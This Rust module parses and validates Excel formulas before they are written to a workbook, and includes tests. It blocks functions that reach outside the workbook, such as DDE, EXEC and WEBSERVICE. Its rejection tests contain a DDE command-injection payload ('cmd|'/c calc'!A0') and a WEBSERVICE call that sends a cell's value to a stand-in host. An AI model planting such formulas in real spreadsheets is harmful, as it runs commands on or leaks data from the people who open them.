// ==============================================================
// Reading a formula
//
// One reader for everything formulas need here: whether one about to be
// written is whole, since a workbook holding a broken one opens with Excel
// offering to repair it; which cells it looks at, so what a change reaches
// can be told; what it says, for the few results worked out in calc.rs; and
// how it reads from another cell, since a formula filled down a column is
// kept once for all the cells it fills.
//
// A formula is kept in the file in one way whatever the person's language:
// English names, commas between arguments.
// ==============================================================

pub const LAST_ROW: u32 = 1_048_576;
pub const LAST_COL: u32 = 16_384;
/// How deep a formula may nest.
const DEEPEST: usize = 64;

/// A block of cells, counted from 1. `sheet` is None for the formula's own.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Place {
    pub sheet: Option<String>,
    pub r1: u32,
    pub c1: u32,
    pub r2: u32,
    pub c2: u32,
}

impl Place {
    pub fn has(&self, row: u32, col: u32) -> bool {
        (self.r1..=self.r2).contains(&row) && (self.c1..=self.c2).contains(&col)
    }
    pub fn one(&self) -> bool {
        self.r1 == self.r2 && self.c1 == self.c2
    }
}

#[derive(Clone, Debug, PartialEq)]
pub enum Node {
    Num(f64),
    Text(String),
    Bool(bool),
    Error(String),
    /// An argument left out: `IF(A1,,2)`.
    Nothing,
    Cells(Place),
    /// A name the workbook gives to something, or part of a table.
    Name(String),
    Call(String, Vec<Node>),
    Op(&'static str, Box<Node>, Box<Node>),
    Minus(Box<Node>),
    Percent(Box<Node>),
    /// Something read as whole and not worked out here.
    Other(Vec<Node>),
}

/// What reading a formula tells.
pub struct Read {
    pub node: Node,
    /// The cells it names, written as they are in it: where each word lies.
    refs: Vec<(usize, usize)>,
    /// Its functions, where each name lies, without any prefix, in capitals.
    pub calls: Vec<(usize, usize, String)>,
    pub sheets: Vec<String>,
    pub names: Vec<String>,
    /// Whether it looks into another file.
    pub outside: bool,
    /// Whether it looks at cells it does not name one by one: those between two it works out, or on several sheets.
    pub loose: bool,
}

/// Functions newer than the file format, kept in a file under a prefix.
const PREFIXED: &[&str] = &[
    "ACOT", "ACOTH", "AGGREGATE", "ARABIC", "BASE", "BETA.DIST", "BETA.INV", "BINOM.DIST", "BINOM.DIST.RANGE", "BINOM.INV", "BITAND", "BITLSHIFT", "BITOR",
    "BITRSHIFT", "BITXOR", "CEILING.MATH", "CEILING.PRECISE", "CHISQ.DIST", "CHISQ.DIST.RT", "CHISQ.INV", "CHISQ.INV.RT", "CHISQ.TEST", "COMBINA", "CONCAT",
    "CONFIDENCE.NORM", "CONFIDENCE.T", "COT", "COTH", "COVARIANCE.P", "COVARIANCE.S", "CSC", "CSCH", "DAYS", "DECIMAL", "ERF.PRECISE", "ERFC.PRECISE",
    "EXPON.DIST", "F.DIST", "F.DIST.RT", "F.INV", "F.INV.RT", "F.TEST", "FLOOR.MATH", "FLOOR.PRECISE", "FORECAST.ETS", "FORECAST.LINEAR", "FORMULATEXT",
    "GAMMA", "GAMMA.DIST", "GAMMA.INV", "GAMMALN.PRECISE", "GAUSS", "HYPGEOM.DIST", "IFNA", "IFS", "ISFORMULA", "LOGNORM.DIST", "LOGNORM.INV", "MAXIFS",
    "MINIFS", "MODE.MULT", "MODE.SNGL", "MUNIT", "NEGBINOM.DIST", "NORM.DIST", "NORM.INV", "NORM.S.DIST", "NORM.S.INV", "NUMBERVALUE", "PDURATION",
    "PERCENTILE.EXC", "PERCENTILE.INC", "PERCENTRANK.EXC", "PERCENTRANK.INC", "PERMUTATIONA", "PHI", "POISSON.DIST", "QUARTILE.EXC", "QUARTILE.INC",
    "RANK.AVG", "RANK.EQ", "RRI", "SEC", "SECH", "SHEET", "SHEETS", "SKEW.P", "STDEV.P", "STDEV.S", "SWITCH", "T.DIST", "T.DIST.2T", "T.DIST.RT", "T.INV",
    "T.INV.2T", "T.TEST", "TEXTAFTER", "TEXTBEFORE", "TEXTJOIN", "UNICHAR", "UNICODE", "VALUETOTEXT", "VAR.P", "VAR.S", "WEIBULL.DIST", "XLOOKUP", "XMATCH",
    "XOR", "Z.TEST",
];
/// Functions whose answer fills several cells, which the file records in a way not written here.
const SPILLS: &[&str] = &[
    "BYCOL", "BYROW", "CHOOSECOLS", "CHOOSEROWS", "DROP", "EXPAND", "FILTER", "GROUPBY", "HSTACK", "LAMBDA", "LET", "MAKEARRAY", "MAP", "PIVOTBY", "RANDARRAY",
    "REDUCE", "SCAN", "SEQUENCE", "SORT", "SORTBY", "TAKE", "TEXTSPLIT", "TOCOL", "TOROW", "UNIQUE", "VSTACK", "WRAPCOLS", "WRAPROWS",
];
/// Functions that reach out of the workbook, to the network or another program, when it is opened.
const REACHES_OUT: &[&str] = &["CALL", "DDE", "EXEC", "EVALUATE", "FILTERXML", "IMAGE", "REGISTER", "REGISTER.ID", "RTD", "SQL.REQUEST", "STOCKHISTORY", "WEBSERVICE"];
/// Functions whose answer changes on its own, or depends on cells named only as it is worked out.
pub const RESTLESS: &[&str] = &["CELL", "INDIRECT", "INFO", "NOW", "OFFSET", "RAND", "RANDBETWEEN", "TODAY"];

const ERRORS: &[&str] = &["#DIV/0!", "#N/A", "#NAME?", "#NULL!", "#NUM!", "#REF!", "#VALUE!", "#GETTING_DATA", "#SPILL!", "#CALC!", "#FIELD!", "#BLOCKED!"];

pub fn is_error(text: &str) -> bool {
    ERRORS.contains(&text)
}

/// `AB12`, dollar signs allowed, as (row, column).
pub fn cell(word: &str) -> Option<(u32, u32)> {
    let w = word.strip_prefix('$').unwrap_or(word);
    let letters = w.bytes().take_while(|b| b.is_ascii_alphabetic()).count();
    let digits = w[letters..].strip_prefix('$').unwrap_or(&w[letters..]);
    if letters == 0 || letters > 3 || digits.is_empty() || digits.len() > 7 || digits.starts_with('0') || !digits.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let row: u32 = digits.parse().ok()?;
    let col = column(&w[..letters])?;
    (row <= LAST_ROW).then_some((row, col))
}

/// A column's number from its letters.
pub fn column(letters: &str) -> Option<u32> {
    if letters.is_empty() || letters.len() > 3 || !letters.bytes().all(|b| b.is_ascii_alphabetic()) {
        return None;
    }
    let n = letters.bytes().fold(0u32, |n, b| n * 26 + u32::from(b.to_ascii_uppercase() - b'A') + 1);
    (n <= LAST_COL).then_some(n)
}

pub fn letters(mut col: u32) -> String {
    let mut out = Vec::new();
    while col > 0 {
        out.push(b'A' + ((col - 1) % 26) as u8);
        col = (col - 1) / 26;
    }
    out.reverse();
    String::from_utf8(out).unwrap_or_default()
}

pub fn named(row: u32, col: u32) -> String {
    format!("{}{row}", letters(col))
}

/// `A1:C9` or `A1`, as a block.
pub fn area(text: &str) -> Option<Place> {
    let (a, b) = text.split_once(':').unwrap_or((text, text));
    let ((r1, c1), (r2, c2)) = (cell(a)?, cell(b)?);
    Some(Place { sheet: None, r1: r1.min(r2), c1: c1.min(c2), r2: r1.max(r2), c2: c1.max(c2) })
}

struct Reader<'a> {
    s: &'a str,
    at: usize,
    deep: usize,
    out: Read,
}

/// Read a formula, without its `=`.
pub fn read(s: &str) -> Result<Read, String> {
    if s.len() > 8192 {
        return Err("it is longer than Excel allows".into());
    }
    let mut r = Reader { s, at: 0, deep: 0, out: Read { node: Node::Nothing, refs: Vec::new(), calls: Vec::new(), sheets: Vec::new(), names: Vec::new(), outside: false, loose: false } };
    let node = r.compare()?;
    r.space();
    if r.at < s.len() {
        return Err(match r.peek() {
            Some(')') => "it closes a bracket it never opened".into(),
            Some(';') => "its arguments are separated with ; and a file needs commas".into(),
            _ => format!("it cannot be read from \"{}\" on", r.s[r.at..].chars().take(20).collect::<String>()),
        });
    }
    r.out.node = node;
    Ok(r.out)
}

impl<'a> Reader<'a> {
    fn peek(&self) -> Option<char> {
        self.s[self.at..].chars().next()
    }
    fn eat(&mut self, t: &str) -> bool {
        let hit = self.s[self.at..].starts_with(t);
        if hit {
            self.at += t.len();
        }
        hit
    }
    fn space(&mut self) {
        while self.peek().is_some_and(|c| matches!(c, ' ' | '\n' | '\r' | '\t')) {
            self.at += 1;
        }
    }

    /// Operators from the loosest to the tightest.
    fn compare(&mut self) -> Result<Node, String> {
        self.deep += 1;
        if self.deep > DEEPEST {
            return Err("it is nested too deeply".into());
        }
        let n = self.level(0)?;
        self.deep -= 1;
        Ok(n)
    }

    fn level(&mut self, n: usize) -> Result<Node, String> {
        const LEVELS: &[&[&str]] = &[&["<>", "<=", ">=", "=", "<", ">"], &["&"], &["+", "-"], &["*", "/"], &["^"]];
        let Some(ops) = LEVELS.get(n) else { return self.prefixed() };
        let mut left = self.level(n + 1)?;
        loop {
            self.space();
            let Some(op) = ops.iter().find(|o| self.s[self.at..].starts_with(**o)) else { return Ok(left) };
            self.at += op.len();
            let right = self.level(n + 1)?;
            left = Node::Op(op, Box::new(left), Box::new(right));
        }
    }

    fn prefixed(&mut self) -> Result<Node, String> {
        self.space();
        let mut minus = false;
        while let Some(c) = self.peek() {
            match c {
                '-' => minus = !minus,
                '+' => {}
                _ => break,
            }
            self.at += 1;
            self.space();
        }
        let mut n = self.joined()?;
        if minus {
            n = Node::Minus(Box::new(n));
        }
        loop {
            self.space();
            if self.eat("%") {
                n = Node::Percent(Box::new(n));
            } else {
                return Ok(n);
            }
        }
    }

    /// A value, and what `:` or a space joins to it: `INDEX(…):B4`, `A1:C9 B2:D4`.
    fn joined(&mut self) -> Result<Node, String> {
        let mut n = self.value()?;
        loop {
            if self.peek() == Some(':') {
                self.at += 1;
                let m = self.value()?;
                n = Node::Other(vec![n, m]);
                self.out.loose = true;
                continue;
            }
            // A space between two blocks is where they cross.
            let from = self.at;
            self.space();
            let blocks = matches!(n, Node::Cells(_) | Node::Name(_) | Node::Other(_));
            if blocks && self.at > from && self.peek().is_some_and(|c| c.is_alphabetic() || matches!(c, '$' | '\'' | '_')) {
                let m = self.value()?;
                n = Node::Other(vec![n, m]);
                continue;
            }
            self.at = from;
            return Ok(n);
        }
    }

    fn value(&mut self) -> Result<Node, String> {
        self.space();
        let Some(c) = self.peek() else { return Err("it ends where a value should be".into()) };
        match c {
            '"' => self.text().map(Node::Text),
            '(' => {
                self.at += 1;
                let mut parts = vec![self.compare()?];
                self.space();
                while self.eat(",") {
                    parts.push(self.compare()?);
                    self.space();
                }
                if !self.eat(")") {
                    return Err("a bracket is not closed".into());
                }
                Ok(if parts.len() == 1 { parts.remove(0) } else { Node::Other(parts) })
            }
            '{' => self.list(),
            '#' => {
                let e = ERRORS.iter().find(|e| self.s[self.at..].to_uppercase().starts_with(**e)).ok_or("it has a # that is not one of Excel's errors")?;
                self.at += e.len();
                Ok(Node::Error(e.to_string()))
            }
            '\'' => {
                let sheet = self.quoted()?;
                self.on_sheet(sheet)
            }
            '[' => {
                self.brackets()?;
                self.out.outside = true;
                // `[1]Sheet!A1`: the rest is read so that where the formula ends is known.
                if self.peek().is_some_and(|c| c.is_alphanumeric() || c == '_') {
                    self.word();
                    if self.eat("!") {
                        self.word();
                    }
                }
                Ok(Node::Other(Vec::new()))
            }
            '@' => Err("it has an @, which a file does not hold; write it without".into()),
            c if c.is_ascii_digit() || c == '.' => self.number(),
            c if c.is_alphabetic() || matches!(c, '$' | '_' | '\\') => self.named(),
            c => Err(format!("a value should be where it has {c}")),
        }
    }

    fn text(&mut self) -> Result<String, String> {
        let mut out = String::new();
        self.at += 1;
        loop {
            let rest = &self.s[self.at..];
            let Some(i) = rest.find('"') else { return Err("a text in it is not closed with a quotation mark".into()) };
            out.push_str(&rest[..i]);
            self.at += i + 1;
            if !self.eat("\"") {
                return Ok(out);
            }
            out.push('"');
        }
    }

    fn quoted(&mut self) -> Result<String, String> {
        let mut out = String::new();
        self.at += 1;
        loop {
            let rest = &self.s[self.at..];
            let Some(i) = rest.find('\'') else { return Err("a sheet's name in it is not closed with '".into()) };
            out.push_str(&rest[..i]);
            self.at += i + 1;
            if !self.eat("'") {
                break;
            }
            out.push('\'');
        }
        if !self.eat("!") {
            return Err(format!("after the sheet '{out}' it needs ! and a cell"));
        }
        Ok(out)
    }

    /// A list written out: `{1,2;3,4}`.
    fn list(&mut self) -> Result<Node, String> {
        self.at += 1;
        loop {
            self.space();
            self.eat("-");
            match self.value()? {
                Node::Num(_) | Node::Text(_) | Node::Bool(_) | Node::Error(_) => {}
                _ => return Err("a list between { and } holds plain values only".into()),
            }
            self.space();
            if self.eat("}") {
                return Ok(Node::Other(Vec::new()));
            }
            if !self.eat(",") && !self.eat(";") {
                return Err("a list is not closed with }".into());
            }
        }
    }

    /// `[…]`, with others inside it.
    fn brackets(&mut self) -> Result<(), String> {
        let mut depth = 0;
        let mut skip = false;
        for (i, c) in self.s[self.at..].char_indices() {
            match c {
                _ if skip => skip = false,
                '\'' => skip = true,
                '[' => depth += 1,
                ']' => {
                    depth -= 1;
                    if depth == 0 {
                        self.at += i + 1;
                        return Ok(());
                    }
                }
                _ => {}
            }
        }
        Err("a [ is not closed".into())
    }

    fn number(&mut self) -> Result<Node, String> {
        let from = self.at;
        let b = self.s.as_bytes();
        let digits = |mut i: usize| {
            while i < b.len() && b[i].is_ascii_digit() {
                i += 1;
            }
            i
        };
        let mut i = digits(from);
        // `3:7` is rows 3 to 7.
        if b.get(i) == Some(&b':') && i > from {
            if let Some(n) = self.rows(None)? {
                return Ok(n);
            }
        }
        if b.get(i) == Some(&b'.') {
            i = digits(i + 1);
        }
        if matches!(b.get(i), Some(b'e' | b'E')) {
            let sign = usize::from(matches!(b.get(i + 1), Some(b'+' | b'-')));
            let end = digits(i + 1 + sign);
            if end > i + 1 + sign {
                i = end;
            }
        }
        self.at = i;
        let n = self.s[from..i].parse::<f64>().map_err(|_| "a number in it cannot be read".to_string())?;
        if self.peek().is_some_and(|c| c.is_alphanumeric() || c == '_') {
            return Err(format!("\"{}\" is neither a number nor a cell", self.s[from..].chars().take(12).collect::<String>()));
        }
        Ok(Node::Num(n))
    }

    fn word(&mut self) -> &'a str {
        let from = self.at;
        while self.peek().is_some_and(|c| c.is_alphanumeric() || matches!(c, '_' | '.' | '$' | '\\' | '?')) {
            self.at += self.peek().map_or(1, char::len_utf8);
        }
        &self.s[from..self.at]
    }

    /// Whole rows, `3:7` or `$3:$7`, when that is what stands here.
    fn rows(&mut self, sheet: Option<String>) -> Result<Option<Node>, String> {
        let from = self.at;
        let row = |w: &str| w.strip_prefix('$').unwrap_or(w).parse::<u32>().ok().filter(|r| (1..=LAST_ROW).contains(r));
        let a = self.word();
        let first = (from, self.at);
        if let Some(r1) = row(a) {
            if self.eat(":") {
                let at = self.at;
                if let Some(r2) = row(self.word()) {
                    self.out.refs.push(first);
                    self.out.refs.push((at, self.at));
                    return Ok(Some(Node::Cells(Place { sheet, r1: r1.min(r2), c1: 1, r2: r1.max(r2), c2: LAST_COL })));
                }
            }
        }
        self.at = from;
        Ok(None)
    }

    fn on_sheet(&mut self, sheet: String) -> Result<Node, String> {
        // `[1]Costs` is a sheet of another file; `Jan:Mar` is several sheets.
        if sheet.contains('[') {
            self.out.outside = true;
        } else if sheet.contains(':') {
            self.out.sheets.extend(sheet.split(':').map(str::to_string));
            self.out.loose = true;
        } else {
            self.out.sheets.push(sheet.clone());
        }
        let several = sheet.contains(':') || sheet.contains('[');
        if self.peek() == Some('#') {
            return self.value();
        }
        if let Some(n) = self.rows(Some(sheet.clone()))? {
            return Ok(if several { Node::Other(Vec::new()) } else { n });
        }
        let from = self.at;
        let w = self.word();
        if w.is_empty() {
            return Err(format!("after the sheet {sheet} it needs a cell"));
        }
        let n = self.cells(w, from, Some(sheet))?;
        Ok(match n {
            Some(n) if !several => n,
            Some(_) => Node::Other(Vec::new()),
            // A name that belongs to one sheet.
            None => {
                self.out.loose = true;
                Node::Name(w.to_string())
            }
        })
    }

    /// The block a word starts, when it names a cell or a column.
    fn cells(&mut self, w: &str, from: usize, sheet: Option<String>) -> Result<Option<Node>, String> {
        let here = (from, self.at);
        let col = |w: &str| column(w.strip_prefix('$').unwrap_or(w));
        if let Some((r1, c1)) = cell(w) {
            self.out.refs.push(here);
            let mark = self.at;
            if self.eat(":") {
                let at = self.at;
                let next = self.word();
                if let (Some((r2, c2)), false) = (cell(next), matches!(self.peek(), Some('(' | '!'))) {
                    self.out.refs.push((at, self.at));
                    return Ok(Some(Node::Cells(Place { sheet, r1: r1.min(r2), c1: c1.min(c2), r2: r1.max(r2), c2: c1.max(c2) })));
                }
                self.at = mark;
            }
            return Ok(Some(Node::Cells(Place { sheet, r1, c1, r2: r1, c2: c1 })));
        }
        if let Some(c1) = col(w) {
            let mark = self.at;
            if self.eat(":") {
                let at = self.at;
                if let Some(c2) = col(self.word()) {
                    self.out.refs.push(here);
                    self.out.refs.push((at, self.at));
                    return Ok(Some(Node::Cells(Place { sheet, r1: 1, c1: c1.min(c2), r2: LAST_ROW, c2: c1.max(c2) })));
                }
                self.at = mark;
            }
        }
        Ok(None)
    }

    fn named(&mut self) -> Result<Node, String> {
        let from = self.at;
        if self.peek() == Some('$') {
            if let Some(n) = self.rows(None)? {
                return Ok(n);
            }
        }
        let w = self.word();
        match self.peek() {
            Some('!') => {
                self.at += 1;
                return self.on_sheet(w.to_string());
            }
            Some('(') => {
                let up = w.to_uppercase();
                let bare = up.trim_start_matches("_XLFN.").trim_start_matches("_XLWS.").to_string();
                self.out.calls.push((from, self.at, bare.clone()));
                self.at += 1;
                let args = self.arguments(&bare)?;
                return Ok(Node::Call(bare, args));
            }
            Some('[') => {
                self.brackets()?;
                self.out.names.push(w.to_string());
                return Ok(Node::Name(self.s[from..self.at].to_string()));
            }
            _ => {}
        }
        if let Some(n) = self.cells(w, from, None)? {
            return Ok(n);
        }
        if w.eq_ignore_ascii_case("TRUE") || w.eq_ignore_ascii_case("FALSE") {
            return Ok(Node::Bool(w.eq_ignore_ascii_case("TRUE")));
        }
        if w.contains('$') {
            return Err(format!("\"{w}\" is not a cell"));
        }
        self.out.names.push(w.to_string());
        Ok(Node::Name(w.to_string()))
    }

    fn arguments(&mut self, name: &str) -> Result<Vec<Node>, String> {
        let mut args = Vec::new();
        self.space();
        if self.eat(")") {
            return Ok(args);
        }
        loop {
            self.space();
            if matches!(self.peek(), Some(',' | ')')) {
                args.push(Node::Nothing);
            } else {
                args.push(self.compare()?);
            }
            self.space();
            if self.eat(")") {
                return Ok(args);
            }
            if !self.eat(",") {
                return Err(match self.peek() {
                    Some(';') => format!("the arguments of {name} are separated with ; and a file needs commas"),
                    None => format!("{name}( is not closed"),
                    Some(c) => format!("inside {name} it has {c} where a comma or a closing bracket should be"),
                });
            }
        }
    }
}

/// A formula made ready for the file, given without its `=`: read to its end,
/// every sheet and name it uses there, its functions named as the file names
/// them. Or why it is not written.
pub fn ready(s: &str, sheets: &[String], names: &[String]) -> Result<String, String> {
    let s = s.trim();
    let r = read(s)?;
    if r.outside {
        return Err("it looks into another file".into());
    }
    for (_, _, f) in &r.calls {
        if REACHES_OUT.contains(&f.as_str()) {
            return Err(format!("{f} reaches out of the workbook when it is opened, which is not written here"));
        }
        if SPILLS.contains(&f.as_str()) {
            return Err(format!("the answer of {f} fills several cells, which cannot be written here; use SUMIFS, INDEX with MATCH or XLOOKUP, or write a formula in each cell"));
        }
    }
    for name in &r.sheets {
        if !sheets.iter().any(|n| n.to_lowercase() == name.to_lowercase()) {
            return Err(format!("the workbook has no sheet named {name}"));
        }
    }
    for name in &r.names {
        if !names.iter().any(|n| n.to_lowercase() == name.to_lowercase()) {
            return Err(format!("{name} is not a cell, a function or a name this workbook has; a text needs quotation marks"));
        }
    }
    let mut fixes: Vec<(usize, usize, String)> = r.refs.iter().map(|&(a, b)| (a, b, s[a..b].to_uppercase())).collect();
    fixes.extend(r.calls.iter().map(|(a, b, f)| (*a, *b, if PREFIXED.contains(&f.as_str()) { format!("_xlfn.{f}") } else { f.clone() })));
    Ok(replaced(s, fixes))
}

fn replaced(s: &str, mut fixes: Vec<(usize, usize, String)>) -> String {
    fixes.sort_by_key(|f| f.0);
    let mut out = String::with_capacity(s.len() + 16);
    let mut at = 0;
    for (a, b, new) in fixes {
        if a < at {
            continue;
        }
        out.push_str(&s[at..a]);
        out.push_str(&new);
        at = b;
    }
    out.push_str(&s[at..]);
    out
}

/// A formula as a person writes it: without the prefixes the file keeps.
pub fn shown(s: &str) -> String {
    s.replace("_xlfn._xlws.", "").replace("_xlfn.", "").replace("_xlpm.", "")
}

/// How a formula reads from a cell `rows` down and `cols` across: what is not
/// held in place with $ moves along. None when it cannot be read.
pub fn moved(s: &str, rows: i64, cols: i64) -> Option<String> {
    let r = read(s).ok()?;
    let fixes = r.refs.iter().map(|&(a, b)| (a, b, moved_word(&s[a..b], rows, cols))).collect();
    Some(replaced(s, fixes))
}

fn moved_word(w: &str, rows: i64, cols: i64) -> String {
    let (dc, rest) = w.strip_prefix('$').map_or(("", w), |r| ("$", r));
    let n = rest.bytes().take_while(|b| b.is_ascii_alphabetic()).count();
    let shift = |v: u32, by: i64, last: u32| u32::try_from(i64::from(v) + by).ok().filter(|v| (1..=last).contains(v));
    let (col, tail) = rest.split_at(n);
    // `$3` holds a row, not a column.
    let (dr, row) = if n == 0 { (dc, tail) } else { tail.strip_prefix('$').map_or(("", tail), |r| ("$", r)) };
    let new_col = if n == 0 { Some(String::new()) } else if dc == "$" { Some(format!("${col}")) } else { column(col).and_then(|c| shift(c, cols, LAST_COL)).map(letters) };
    let new_row = if row.is_empty() { Some(String::new()) } else if dr == "$" { Some(format!("${row}")) } else { row.parse().ok().and_then(|r| shift(r, rows, LAST_ROW)).map(|r| r.to_string()) };
    match (new_col, new_row) {
        (Some(c), Some(r)) => format!("{c}{r}"),
        _ => "#REF!".into(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ok(s: &str) -> String {
        ready(s, &["Costs".into(), "My Sheet".into()], &["Rate".into(), "Sales".into()]).unwrap()
    }
    fn no(s: &str) -> String {
        ready(s, &["Costs".into()], &[]).unwrap_err()
    }

    #[test]
    fn whole_formulas_are_taken_and_named_as_the_file_names_them() {
        assert_eq!(ok("sum(b2:b4)"), "SUM(B2:B4)");
        assert_eq!(ok("XLOOKUP(A1,A:A,B:B)"), "_xlfn.XLOOKUP(A1,A:A,B:B)");
        assert_eq!(ok("IF(A1>=10,\"big; (yes)\",\"\")&\" \"\"x\"\"\""), "IF(A1>=10,\"big; (yes)\",\"\")&\" \"\"x\"\"\"");
        assert_eq!(ok("'My Sheet'!$A$1*Costs!B2+Rate%"), "'My Sheet'!$A$1*Costs!B2+Rate%");
        assert_eq!(ok("SUM(Sales[Amount])-SUM(3:5)"), "SUM(Sales[Amount])-SUM(3:5)");
        assert_eq!(ok("IF(A1,,-2^2)"), "IF(A1,,-2^2)");
        assert_eq!(ok("SUM(A1:INDEX(A:A,4)) * {1,2;3,4}"), "SUM(A1:INDEX(A:A,4)) * {1,2;3,4}");
        assert_eq!(ok("log10(10)+LOG10"), "LOG10(10)+LOG10");
    }

    #[test]
    fn a_broken_formula_is_refused_saying_what_is_wrong() {
        for (f, why) in [
            ("SUM(B2:B4", "not closed"), ("SUM(B2:B4))", "never opened"), ("SUM(B2;B4)", "commas"), ("A1+", "ends where a value"), ("\"open", "quotation mark"),
            ("Missing!A1", "no sheet named Missing"), ("B2*Rent", "needs quotation marks"), ("A1 A2 +* 3", "a value should be"), ("[Other.xlsx]Costs!A1", "another file"),
            ("WEBSERVICE(\"https://x.example/\"&A1)", "reaches out"), ("FILTER(A1:A9,B1:B9>2)", "several cells"), ("3apples", "neither a number"), ("cmd|'/c calc'!A0", "cannot be read"),
        ] {
            assert!(no(f).contains(why), "{f}: {}", no(f));
        }
        assert!(no(&"(".repeat(200)).contains("deeply"));
        assert!(no(&format!("{}1{}", "(".repeat(200), ")".repeat(200))).contains("deeply"));
    }

    #[test]
    fn a_formula_filled_down_reads_from_each_cell() {
        assert_eq!(moved("A2*$B$1+C$2+$D2", 3, 1).unwrap(), "B5*$B$1+D$2+$D5");
        assert_eq!(moved("SUM(A:A)+SUM(2:2)&\"A2\"", 1, 1).unwrap(), "SUM(B:B)+SUM(3:3)&\"A2\"");
        assert_eq!(moved("'A1'!A1+LOG10(A1)", 1, 0).unwrap(), "'A1'!A2+LOG10(A2)");
        assert_eq!(moved("A1", -1, 0).unwrap(), "#REF!");
        assert_eq!(moved("SUM($3:$5)", 2, 0).unwrap(), "SUM($3:$5)");
    }

    #[test]
    fn cells_are_named_and_read() {
        for (n, c) in [("A1", (1, 1)), ("Z9", (9, 26)), ("AA10", (10, 27)), ("XFD1048576", (LAST_ROW, LAST_COL))] {
            assert_eq!(cell(n), Some(c));
            assert_eq!(named(c.0, c.1), n);
        }
        for n in ["XFE1", "A0", "A1048577", "A", "1", "ABCD1", "A01"] {
            assert_eq!(cell(n), None, "{n}");
        }
    }
}
